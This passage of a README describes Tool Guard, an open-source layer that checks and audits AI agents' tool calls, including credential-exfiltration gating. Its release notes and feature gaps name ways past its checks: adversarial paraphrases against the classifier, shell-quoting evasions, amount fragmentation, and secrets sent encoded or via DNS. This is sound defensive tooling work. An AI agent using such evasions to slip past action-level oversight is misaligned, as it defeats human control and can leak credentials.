> of 65 credential stores. It asks before a credential variable such as
> `$GITHUB_TOKEN` is sent to a network program, and denies the value sent
> encoded or through DNS. Stores with a generic file name and macOS or
> Windows locations are not covered. See
> [Release-Notes.md](Release-Notes.md).
> **New in 0.8.1:** no change to Tool Guard's behavior. Binaries and the
> container image are built with Go 1.26.9, which fixes nine reachable
> standard-library vulnerabilities. Go users should pin `v0.8.1`:
> the module proxy recorded `v0.8.0` from an earlier commit than the
> `v0.8.0` git tag (Python SDK packaging, release scripts and docs differ;
> Go source is identical). See [Release-Notes.md](Release-Notes.md).
> **New in 0.8.0 (breaking):** policy YAML `mode` is authoritative;
> duplicate policy/rule identities are rejected; new audit writes use canonical
> v2 and must not be resumed by a 0.7 writer; and direct access to
> `engine.LLMClassifyHook` is replaced by its synchronized getter/setter.
> `llm_classify` gains a System One backend (`backend: systemone`). It is
> text-only, makes a network call for each classified prompt, and its fixed 0.6
> floor is not calibrated for your traffic.
> Upgrade every writer and verifier that shares a chain together, run `tg lint`
> and `tg simulate` before rollout, and follow the exact migration checklist in
> [Release-Notes.md](Release-Notes.md).
> **New in 0.7.0 (breaking):** policy loading is strict everywhere —
> `schema_version: 1` declared (omitted still loads as v1), unknown or
> misspelled fields are load errors, the no-op `deep_evaluation` field
> is removed, and a policy file must be exactly one YAML document. One
> bad file fails its whole policy set: `tg-proxy` refuses to start,
> while `tg hook` without `-fail-closed`/`-fail-closed-tools` enforces
> **nothing** on a failed load (the error is reported on stderr). Run
> `tg lint` on every policy file **before** upgrading; migration notes
> in [docs/operating.md](docs/operating.md).
> **New in 0.6.0:** reversibility-aware gating — a deterministic,
> offline classifier exposing `reversibility`
> (`reversible`/`recoverable`/`irreversible`/`unknown`) as an ordinary
> policy condition field, plus a shipped
> [irreversibility floor](policies/irreversibility_floor.yaml) that a
> more permissive policy cannot override (max-severity resolution) and
> that escalates `unknown` as well as `irreversible`; `tg protect
> claude` / `tg status` / `tg unprotect` for one-command, preview-first,
> exactly-reversible protection of a coding agent; an
> [OpenAPI spec](api/openapi.yaml) for `tg-proxy` with conformance
> tests; and platform-native config roots for the managed policy/audit
> location.
> **New in 0.5.0:** a per-request evaluator panic on `tg-proxy` now always
> denies and audits (previously it dropped the connection with no record);
> `tg-proxy` verifies the full audit chain on startup, not just the tail;
> `tg hook -unknown-tools-deny`; a real, quote-aware shell tokenizer
> behind `-protect-paths` (the old scanner's documented quoting/
> substitution/variable-expansion evasions are now caught or fail closed);
> and a new [Python SDK](sdk/python/README.md) with LangChain/AutoGen/
> native/MCP adapters, plus partial progress on five public 1.0-roadmap
> items (conformance corpus, throughput floor, provenance attestation,
> policy-compatibility net, documented review process) — see
> [CHANGELOG.md](CHANGELOG.md) for the full list.
> **New in 0.4.0:** correct path-prefix matching on Windows (deny-lists in
> `path_classify`/`write_classify`/`-protect-paths` were previously silently
> inert there). **New in 0.3.0:** `write_classify` and `http_classify` —
> file-write and egress governance — plus `tg hook -audit-log` and
> `tg coverage`. **New in 0.2.0:** velocity tracking that closes the
> amount-fragmentation bypass, the `tg hook` coding-agent guard,
> `-protect-paths` self-protection, five new operators, and `tg simulate`.
> See [Release-Notes.md](Release-Notes.md).

Features absent from this repo today:

- **Single-model classifier.** The semantic classifier is one local
  Gemma. A single model can be bypassed by adversarial paraphrases —
  the measured per-class numbers from our own harness are in
  [docs/battle-test-results.md](docs/battle-test-results.md); run
  `cmd/battle-test` against your own policies to measure it for your
  taxonomy. Voting across several off-the-shelf Ollama models would
  reduce this, but is not built.
- **No voice-print matching.** The audio classifier reads the
  PROMPT ("clone the voice of X"). It does not analyse a reference
  voice sample. Pretrained speaker-embedding models (e.g.
  ECAPA-TDNN via SpeechBrain) exist and could be integrated, but
  no such integration exists today.
- **No PII redaction in this repo.** Free-text fields are hashed
  into the audit log as-is. Put a redaction layer in front of the
  proxy — for example, Microsoft Presidio or your existing DLP
  pipeline — or use Tool Guard Enterprise, which applies schema-driven
  redaction before the trace is written.
- **No compliance evidence-pack exporter in this repo.** Every
  decision is in the audit log; turning that into an evidence bundle
  is a manual step. Tool Guard Enterprise ships a signed Evidence
  Pack export with a HIPAA §164.312 control mapping and an offline
  verifier. The mapping is operator-maintained; it is not a
  certification or compliance guarantee.
- **No managed hosting.** You run the proxy. You run Ollama. You own
  the operations. There is no hosted version.
- **No receipt resolver.** Decision receipt URNs are deliberately opaque and
  non-resolvable. Building a lookup endpoint requires authentication,
  field-level disclosure policy, retention/rotation search, and rate limiting.
- **No gRPC variant.** REST `POST /evaluate` only.
- **No Node client SDK.** A Python SDK ships at
  [`sdk/python/`](sdk/python/README.md) (PyPI distribution
  `tool-guard-core` beginning with v0.8.0; import name `toolguard`) with
  adapters for LangChain, AutoGen, native
  OpenAI/Anthropic tool use, and MCP. For other languages, the
  `tg-proxy` HTTP surface is specified in
  [`api/openapi.yaml`](api/openapi.yaml) (with conformance tests) and
  documented in `docs/integration.md`; the request/response shapes are
  small enough to hand-write a client.
- **Battle-test catalogue is Gemma-4-only.** Today's bypass numbers
  reflect Gemma's failure modes specifically; other models will
  fail differently.

For the precise Core / Enterprise boundary — and the list of things
that exist in neither edition — see
[docs/oss-vs-enterprise.md](docs/oss-vs-enterprise.md).

## Where it fits

Tool Guard governs **what an agent does**. Many AI-safety tools govern
**what a model says**. They are complementary layers.

| Category | Primary layer | What it primarily checks |
|---|---|---|
| Prompt and response filters | Model input/output | Whether text should be accepted, refused, rewritten, or classified |
| Content classifiers | Model input/output | Whether generated or requested content matches safety categories |
| Conversation-flow guardrails | Dialogue flow + content | Whether a conversation follows an allowed path or response flow |
| Structured-output validators | Model output | Whether model output matches a schema, regex, topic, or format requirement |
| Pre-deployment eval suites | Test/eval time | Whether prompts and responses pass benchmark or regression checks before release |
| **Tool Guard Core** | **Tool execution** | **What action is about to run** — SQL/path/shell/write/HTTP/LLM classifiers plus policy evaluation on the structured tool call, before the API executes; tamper-evident audit trail |

Use prompt and response guardrails when you need to control model text.
Use Tool Guard when agents call tools that touch money, customer data,
infrastructure, databases, filesystems, or generative APIs. Most
production agent stacks need both: model-layer controls for language,
and action-layer controls for execution.

## Contributing

See [`CONTRIBUTING.md`](CONTRIBUTING.md). Bug reports and PRs welcome;
security issues go through [`SECURITY.md`](SECURITY.md), not GitHub
issues. Community standards in [`CODE_OF_CONDUCT.md`](CODE_OF_CONDUCT.md).
Notable changes per release are recorded in
[`CHANGELOG.md`](CHANGELOG.md).

## License

Apache 2.0. See [`LICENSE`](LICENSE) and [`NOTICE`](NOTICE).
